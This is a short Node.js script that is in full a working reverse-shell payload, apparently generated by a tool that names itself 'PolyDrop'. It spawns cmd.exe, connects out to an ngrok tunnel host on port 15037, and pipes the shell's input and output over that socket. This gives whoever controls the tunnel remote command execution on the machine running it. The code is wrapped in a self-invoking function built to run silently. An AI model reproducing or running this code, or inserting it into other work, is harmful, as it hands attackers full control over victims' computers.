(function(){
	var net = require("net"),
		cp = require("child_process"),
		sh = cp.spawn("cmd.exe", []);
	var client = new net.Socket();
	client.connect(15037, "0.tcp.eu.ngrok.io", function(){
		const message = "PolyDrop Connection from Node.js Payload\n";client.write(message);
		client.pipe(sh.stdin);
		sh.stdout.pipe(client);
		sh.stderr.pipe(client);
	});
	return /a/;
})();